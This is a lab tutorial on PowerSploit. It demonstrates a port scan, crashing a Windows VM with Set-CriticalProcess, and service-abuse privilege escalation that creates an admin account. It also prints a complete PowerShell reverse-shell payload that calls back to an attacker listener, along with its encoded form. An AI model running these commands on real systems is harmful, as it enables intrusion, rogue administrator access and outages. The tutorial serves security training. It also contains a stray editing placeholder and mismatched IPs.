# PowerSploit

# Windows VM

# What is PowerSploit?

PowerSploit is a collection of `PowerShell` modules that might be a huge help to penetration testers. The modules consists of commands such as:

`Out-EncryptedScript` ->  which encrypts a file.

`Get-Keystrokes` -> Registers the keystrokes that were pressed.

`Get-TimedScreenshot` -> Takes screenshots at regular intervals.

`Invoke-Portscan` -> A very basic port scan.

The list goes on and on so we will get into that straight away.

# PowerSploit Modules

The tool is divided into several categories based on the tasks that certain modules perform. We have:

`Code Execution` -> Execute code on a target machine.

`Script Modification` -> Modify and/or prepare scripts for execution on a compromised machine.

`Persistence` -> This lets an attacker keep a `PowerShell` payload running on a compromised Windows host after reboots and logoffs.

`AntivirusBypass` -> A method of sneaking past the antivirus software.

`Exfiltration` -> This gets all kinds of data from the compromised host. The information might include credentials, current screenshots of what a person is doing, memory dumps of processes, and so on.

`Mayhem` -> This breaks the computer, stops it, or prevents it from running at all.

`Privesc` -> This upgrades our privileges on the compromised host so that we can gain more access by becoming a user with higher capabilities than we already have. Normally, we should not be able to do this because of the restrictions that administrators place on us.

`Recon` -> the process used to gather information about a target's systems, networks, and people before launching an attack. 

The last module provides supporting tools. `Recon\Dictionaries` provides wordlists that will help us fuzz the compromised host.

# Using a command from the `RECON` module

One of the necessary tasks for gaining further access to a host is scanning its open ports. This gives us better knowledge of potential attack targets. `PowerSploit` provides such a command that is very much `nmap`-like.

>[!IMPORTANT]
>
> What is Nmap? -> Nmap is a popular network-scanning tool. It can discover hosts and services, and its Nmap Scripting Engine (NSE) can run scripts for tasks such as discovery and vulnerability checks. Some NSE scripts are intrusive, so use them only when authorized. Nmap also has options for techniques such as decoy scanning. PowerSploit's `Invoke-Portscan` is a simpler port scanner with fewer scanning and reporting options than Nmap.

First we are going to run very simple command.

``` powershell
Invoke-Portscan -Ports "23,22,21,8080,8000,3389" -Hosts 10.10.208.216 -oN C:\Users\Administrator\Desktop\scan.txt 
```
## Syntax

>[!IMPORTANT]
>
>What are Ports? -> You can easily imagine ports as windows to our house. Someone can say "HI!" through an open window. If a window is closed, people outside cannot interact with you through that window. It is similar with ports that connect to certain services on a host. For example, on my host (my current IP address), `10.10.208.216`, I can have a web service at port `80`, which is the standard port for HTTP websites.


This command scans six ports on a specific host. The scan results are written to the provided file in a readable format.
The flags that made it possible:

### Ports flag

`Ports` -> Here we choose the ports that will be scanned. There are also similar commands called `TopPorts`. Top Ports chooses ports from a prepared list of popular ports used in the industry. The default number is 50. In our case, we chose ports `23`, `22`, `21`, `8080`, `8000`, and `3389` to be scanned.

Those specific ports are:

`21` -> FTP (`F`ile `T`ransfer `P`rotocol)

`22` -> SSH (`S`ecure `Sh`ell)

`23` -> Telnet

`8080` -> Sometimes this port is used for HTTP websites as an alternative for  port `80`

`8000` -> Also an alternative for port `80`

`3389` -> RDP (`R`emote `D`esktop `P`rotocol)

### Hosts flag

`Hosts` -> With this flag, we specify which computer or host on the network to use. In this example, I chose my own IP address, which makes me scan my own host. However, we could scan multiple hosts using `-Hosts "10.10.208.216,10.10.208.217,10.10.208.218"` or scan the whole network with CIDR notation: `-Hosts "10.10.208.1/24"`.

### File output flag

`-oN` -> This makes the output transferred to a file more readable for humans. We also have:

`-oG` -> A line-oriented plain-text format designed for quick filtering with `Unix` tools like `grep`.

`-oX` -> The preferred format for programmatic use.

`-oA` -> A combination of all the formats above.

After the flag, we also provide the path where the file should be saved.

Now, let's run the command. Assuming we have `PowerShell` open, let's paste the command inside it.

``` powershell
Invoke-Portscan -Ports "23,22,21,8080,8000,3389" -Hosts 10.10.208.216 -oN C:\Users\Administrator\Desktop\scan.txt 
```
![img](./images/img2-1.png)

After brief moment we got our results.

![img](./images/img3-1.png)

Those results are very narrow and are also shortened. To get broader results, let's open the file that was saved on our desktop.

![img](./images/img4-1.png)

![img](./images/img5-1.png)

Here we can see line by line which ports were open and which ports were closed. As we can see from the screen the port 3389 was open. This would make a lot of sense. Why? The port `3389` (`RDP`) is used to connect with remote `Windows` hosts. This is the protocol that let's us access the Antilab machines even those they are far far away from us. It must be open if we want to connect to this specific machine with this protocol.

# Using a command from the `MAYHEM` module

As the title suggests, our command would cause `Mayhem` (synonym: chaos) in the Windows system. One of the commands you can use within the Mayhem module is `Set-CriticalProcess`.

## What does `Set-CriticalProcess` do?

The command marks the elevated PowerShell process that is currently running in the terminal as a critical process. PowerSploit does this using the Windows process-break-on-termination mechanism. If a critical process is terminated, Windows usually reports a bug check and may show a blue screen. The stop code is commonly `CRITICAL_PROCESS_DIED (0xEF)`, but it can vary depending on how the critical process or thread is terminated.

>[!NOTE]
>
> Why is Windows doing that? -> Normally, some Windows system processes are also flagged as `BreakOnTermination`. Those processes are either crucial for the system to function or are heavily involved in Windows security. Windows uses the process-critical state to protect system integrity. If a critical process or thread terminates unexpectedly, Windows is designed to bug-check rather than continue in a potentially damaged state.

>[!IMPORTANT]
>
> The steps shown below will temporarily `destroy` your VM. If this happens, click `Destroy` and then `Start` to get a fresh VM.

### How to `"re-made"` the VM in case of a crash

First click `Destroy` button:

![img](./images/img6-1.png)

Then click `Start` button:

GIVE THE STARTING PHOTO 


## Using the `Set-CriticalProcess`

Yet again open the elevated `PowerShell` just like previously.

Paste this command inside:

```powershell
Set-CriticalProcess
```

After running it you will get the warning about the crash that will occur after terminating the PowerShell process. Write `'Y'` and press enter.

![img](./images/img7-1.png)

If nothing pop-ups in meantime everything should be all right. Let's double check if the command is working by checking if the flag is attached to the process.

Let's verify it with this command that we are going to paste inside `PowerShell`. `IsProcessCritical` is the supported API for Windows 8.1 and newer:

```powershell
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

public class ProcFlags {
    [DllImport("kernel32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    public static extern bool IsProcessCritical(
        IntPtr processHandle,
        [MarshalAs(UnmanagedType.Bool)] ref bool isCritical
    );
}
"@

$handle = (Get-Process -Id $PID).Handle
$isCritical = $false

if ([ProcFlags]::IsProcessCritical($handle, [ref]$isCritical)) {
    "PID: $PID | IsCritical: $isCritical"
} else {
    "Failed to query process-critical state. Win32 error: {0}" -f [Runtime.InteropServices.Marshal]::GetLastWin32Error()
}
```

![img](./images/img8-1.png)

As we can see, the process is marked as critical.

Now simply get out of the `PowerShell` terminal.

![img](./images/img9-1.png)

You won't see sparks coming out of your host. However, trying to open anything will result in failure. You cannot do anything because our attack succeeded. To see the real results, you need to close the VM tab and open it again via the `"Connect via browser (RDP)"` button.

![img](./images/img10-1.png)

After a brief moment of waiting, you will see an error indicating that our machine is down. We successfully put the machine down.

![img](./images/img11-1.png)

>[!IMPORTANT]
>
> Remember to reboot your device using the tips I showed earlier!

# Using a command from the `PRIVESC` module

The `PRIVESC` module stands for privilege escalation. This is exactly what we are going to do with the commands in this module. The command I am going to show is `Invoke-ServiceAbuse`. The working process is fairly straightforward.

## How does our command work?

>[!IMPORTANT]
>
> Most Windows services run as the LocalSystem account (`SYSTEM`) — the `highest-privilege` account on the box. A service's configuration includes binPath: the actual executable Windows runs when the service starts. If your user has permission to modify that service's configuration, you can point binPath at any command you want. When the service starts, Windows dutifully runs your command as SYSTEM.

We give the function a service that we have permission to modify. It temporarily repoints that service's binary to our command, starts the service so the command executes as `SYSTEM`, and then restores the service. The default command creates a new local administrator.

Now, let's see the default behavior of our command.

First, we need to choose the `Service` we are going to provide to our command.

To do that, paste this into the `PowerShell` terminal:

```powershell
Get-Service | Where-Object Status -eq  "Running"
```

This prints the names of the services that are `Running`.

![img](./images/img12-1.png)

I will choose the service called `Spooler` as the value for our command's flag.

![img](./images/img13-1.png)

>[!IMPORTANT]
>
> Here we can choose pretty much any listed service. This is mostly possible because we are using an administrator account. If that is not the case, look for a service that:
>
> A -> You can start and stop 
>
>B -> You have permission to modify its configuration.

Now that we have our service name ready, let's run a command that will create a new user with default credentials in the Administrators group. Paste this into `PowerShell` and run it.

```powershell
Invoke-ServiceAbuse -Name Spooler
```

![img](./images/img14-1.png)

Here we can see which service we abused and which command was used. The command created an administrator account with the following credentials:

user -> `john`

password -> `Password123!`

We can verify whether the new user exists in the Administrators group by using this command:

```powershell
net localgroup  Administrators
```

![img](./images/img15-1.png)

As we can see, we successfully managed to create a new administrator user in the system.

Now let's try to execute other commands with our `Invoke-ServiceAbuse` command using a different service as well.

```powershell
msg * "Hacker was here :)"
```

This creates a pop-up window with the message we provide.

Now let's find a new `Service` to use.

Just like before:

```powershell
Get-Service | Where-Object Status -eq  "Running"
```

For myself, I will choose the service called `lfsvc`.

![img](./images/img16-1.png)


So let's combine this command with the `Invoke-ServiceAbuse`.

```powershell
Invoke-ServiceAbuse -Name lfsvc -Command 'msg * "Hacker was here :)"'
```

![img](./images/img17-1.png)


# Using a command from the `SCRIPT MODIFICATION` module

This module is solely focused on modifying or preparing scripts that we are going to run on an already compromised host.

One of the commands that we will test from this module is `Out-EncodedCommand`.

## How does the command work?

The command creates a `PowerShell` script that can be pasted into a command prompt.

The scenario for using this command is as follows: You compromise a machine, obtain a shell, and want to execute a `PowerShell` script as a payload. This technique avoids the need for an interactive `PowerShell` shell and can avoid some script-file execution-policy checks. Encoding a command does not defeat every security control.

Our goal is to include the `reverse shell` command in this script and run it so that we acquire a `reverse shell` on another computer.

First, let's start another host, which is our `Linux VM`.

![img](./images/Linux_VM_open.png)



While we wait for the host to start, we need to prepare a `reverse shell`.

>[!IMPORTANT]
>
> What is a Reverse Shell? -> A technique for gaining command-line control of a compromised machine, where the target connects back to the attacker rather than the attacker connecting into the target.

This is our "`payload`" that we are going to pass for the `Out-EncodedCommand`:

```powershell
$LHOST = "10.10.239.129"; $LPORT = 6934; $TCPClient = New-Object Net.Sockets.TCPClient($LHOST, $LPORT); $NetworkStream = $TCPClient.GetStream(); $StreamReader = New-Object IO.StreamReader($NetworkStream); $StreamWriter = New-Object IO.StreamWriter($NetworkStream); $StreamWriter.AutoFlush = $true; $Buffer = New-Object System.Byte[] 1024; while ($TCPClient.Connected) { while ($NetworkStream.DataAvailable) { $RawData = $NetworkStream.Read($Buffer, 0, $Buffer.Length); $Code = ([text.encoding]::UTF8).GetString($Buffer, 0, $RawData -1) }; if ($TCPClient.Connected -and $Code.Length -gt 1) { $Output = try { Invoke-Expression ($Code) 2>&1 } catch { $_ }; $StreamWriter.Write("$Output`n"); $Code = $null } }; $TCPClient.Close(); $NetworkStream.Close(); $StreamReader.Close(); $StreamWriter.Close()
```

>[!IMPORTANT]
>
> REMEMBER! Replace the IP address with the IP address of your Linux VM. The photo below shows where you can easily find it.

Now let's open a listener in the `LINUX VM`. To do that, first click the terminal icon and then paste this command inside:

```bash
nc -lnvp 6934
```

![img](./images/Linux_Terminal_Open.png)

![img](./images/img18-1.png)

The netcat process is now waiting for an incoming network connection on port `6934`. Netcat implementations differ, and whether a listener remains available after a connection closes depends on the implementation and its options; do not assume it will accept another connection automatically. Use this only in an isolated, authorized lab. The next step in this demonstration combines the earlier payload with `Out-EncodedCommand`:


```powershell
Out-EncodedCommand -ScriptBlock {$LHOST = "10.10.238.142"; $LPORT = 6934; $TCPClient = New-Object Net.Sockets.TCPClient($LHOST, $LPORT); $NetworkStream = $TCPClient.GetStream(); $StreamReader = New-Object IO.StreamReader($NetworkStream); $StreamWriter = New-Object IO.StreamWriter($NetworkStream); $StreamWriter.AutoFlush = $true; $Buffer = New-Object System.Byte[] 1024; while ($TCPClient.Connected) { while ($NetworkStream.DataAvailable) { $RawData = $NetworkStream.Read($Buffer, 0, $Buffer.Length); $Code = ([text.encoding]::UTF8).GetString($Buffer, 0, $RawData -1) }; if ($TCPClient.Connected -and $Code.Length -gt 1) { $Output = try { Invoke-Expression ($Code) 2>&1 } catch { $_ }; $StreamWriter.Write("$Output`n"); $Code = $null } }; $TCPClient.Close(); $NetworkStream.Close(); $StreamReader.Close(); $StreamWriter.Close()}
```

Paste this into `PowerShell`.

![img](./images/img19-1.png)

Our command has produced the encoded `payload`. We can verify whether it works by pasting the output of the previous command into the `PowerShell` terminal.

```powershell
powershell  -E "cwBhAGwAIABhACAATgBlAHcALQBPAGIAagBlAGMAdAA7AGkAZQB4ACgAYQAgAEkATwAuAFMAdAByAGUAYQBtAFIAZQBhAGQAZQByACgAKABhACAASQBPAC4AQwBvAG0AcAByAGUAcwBzAGkAbwBuAC4ARABlAGYAbABhAHQAZQBTAHQAcgBlAGEAbQAoAFsASQBPAC4ATQBlAG0AbwByAHkAUwB0AHIAZQBhAG0AXQBbAEMAbwBuAHYAZQByAHQAXQA6ADoARgByAG8AbQBCAGEAcwBlADYANABTAHQAcgBpAG4AZwAoACcAaABWAEwALwBhADQASgBBAEYAUAA5AFgAagBwAEMAaABrAEUAZABXAGoARgBaAHMAVQBHADUAdABRAGMAegBJAHgAbgA2AEkAcwBWADMANgBLAHAAZgBkAGgAVAA3ADcAdwB1AGgALwAzADEAMQBhADYAZABvAFkAQwBIAHEAZgA5AC8AbgB5ADMAdgBtADAALwBwAFAAagBqAHMAZwB0AEsAVgBrAFYASwBwADkAcQByAFUARwB0AGUAcgBYAFUASQBsAHAALwA0AEEAeABWADUAZgBxAG0AVgBwAGYASABrAFQAMgB3AHcAdwBBADQAUwB1AGcAWgBOAHEAWQB6ACsAUQBRAFAANQBTAGQAUwBWADMAZwBMAHcASgBpAGUASwBMAHAAMgBzAEMAMQBuAEoAbwBhAFUAUwA5ADUARwBSAEEAcwBYAEkAMgBCAEwAYQBYAEgAMgBvADQAKwBBAEsAYQB3AHIAWQB2AG8ANQBCAE8AWgBEAFYASQB6AHEATwBUAFIAZgAxAEkAdQBlAFoAKwAxAHIARgBPAEMAZgAyAHIAVAA0AGoANQBhADIARQB4AFQAZABNAEkAbgBuAHEAbABPAE0ARQBwAEMARQBUAGoASwBkAC8AcgBSADEAZAB6AEgAQwBrAG4AWgAyAEMATwBNADMAWQBsAFcAcQA4AHEAWQAyADgAeQBBAEUAbwB1AGMARwB0AEEAWABuAGsAZwAyACsAUQBiADUATwA1AFUASQBEADkASgA0AGgAYQA2ADkAWgBFAEwASgBKAEMASQBxAG0ARABkAGwARwBnAGEAcQBCAEkAbABWAE4AcgAyAGYAZABsAEUAbQBsAGYATwB5AE0AOQBvAEgAUABjAEsANQBtAHMAWQBVAFAAVQBxAGkAUABFAGIAWgBJAGcAWAB2AEMARAAvAGoAcwByAGQAbAA4AEcAWABVAGIAUgBuAGIAaABFAGkAbgBhAEgAQgBOAE4AeQB5AEQANwBGAGcAbQBtAHYAdwA5AEIAVABNAGIAOQBOAEMATwBMAEoATwBZAE0AaQBYAFgAbwAyAGsAbAB3AGwAYQBnAFYAdwBXAGcAbgB6AHoAMgArAEYAZwBzAHcASAA3AGEAcgBDAE8ASQA0AEUARgB4AGEASwBxAEYAQgBxAG4AZABYAEYAdABrAFQAagA2AEUAMwBWADgASgAzAEYAVgBuADgAQwBZAGUAWABYAHMAbwA4AFAAMwBnAHAATgA1AHIARwBrAHoAQwBVACsAbgAxACsATQA2AGsAZABpAGgAagAwAGkAMwBYAEwANABmAGsARgB1AG8AQwB6ADMAQQB6ACsAQgBnAD0APQAnACkALABbAEkATwAuAEMAbwBtAHAAcgBlAHMAcwBpAG8AbgAuAEMAbwBtAHAAcgBlAHMAcwBpAG8AbgBNAG8AZABlAF0AOgA6AEQAZQBjAG8AbQBwAHIAZQBzAHMAKQApACwAWwBUAGUAeAB0AC4ARQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApACkALgBSAGUAYQBkAFQAbwBFAG4AZAAoACkA"
```

>[!IMPORTANT]
>
> Remember! The command above will be different for everyone, so paste the command that you generated.


>[!NOTE]
>
> Where might this come in handy? -> Sometimes command-line controls or application controls restrict which commands or script contents can be used. Encoding can make some controls harder to match, but it is not a reliable bypass: modern PowerShell protections, antivirus products, AMSI, and application-control solutions such as AppLocker or WDAC may inspect, block, or log the decoded payload.

![img](./images/img20-1.png)

Now check what happened on our `listener` terminal inside the `LINUX VM`.

![img](./images/img21-1.png)

We successfully managed to land a reverse-shell inside the `Windows` machine.

We can verify if the `reverse shell` is working properly by trying some `Windows` commands on it.

![img](./images/img22-1.png)

As we can see everything is working.


# Quick Summary

As you can see, PowerSploit is a tremendously powerful tool that can be used in many different situations. I have barely scratched the surface of the real capabilities of this tool. I encourage you to explore it further.


# Short quiz

**What is port `3389` for?**

<details><summary>A) MYSQL</summary>❌ Wrong.</details>
<details><summary>B) RDP (Remote Desktop Protocol)</summary>✅ Correct.</details>
<details><summary>C) NDPS (Novell Distributed Print Services)</summary>❌ Wrong.</details>
<details><summary>D) SSH (Secure Shell)</summary>❌ Wrong.</details><br>


**What happens when a critical process in `Windows` is terminated?**

<details><summary>A) Administrator would get a notification that one of his computer has some problems.</summary>❌ Wrong.</details>
<details><summary>B) We will get pop-up window with a warning that we need to reset our computer.</summary>❌ Wrong.</details>
<details><summary>C) Nothing</summary>❌ Wrong.</details>
<details><summary>D) Windows will typically bug-check, often showing a Blue Screen.</summary>✅ Correct.</details><br>


**What is the module `PRIVESC` used for?**

<details><summary>A) Reconnaissance</summary>❌ Wrong.</details>
<details><summary>B) Crashing down the host's system.</summary>❌ Wrong.</details>
<details><summary>C) Elevating our privileges</summary>✅ Correct.</details>
<details><summary>D) Modifying the malicious script</summary>❌ Wrong.</details><br>

# Finished?

[Go back reading about Dynamic Link Library (DLL) Hijacking](https://github.com/blackhillsinfosec/FreeLabFriday_Labs/blob/main/Decks/CORE_v3.1/PER/Dynamic_Link_Library_Hijacking.md)

[Go back reading about Access Token Manipulation](https://github.com/blackhillsinfosec/FreeLabFriday_Labs/blob/main/Decks/Green_Expansion_v2/V2Deck/PE/Access_Token_Manipulation.md)




















































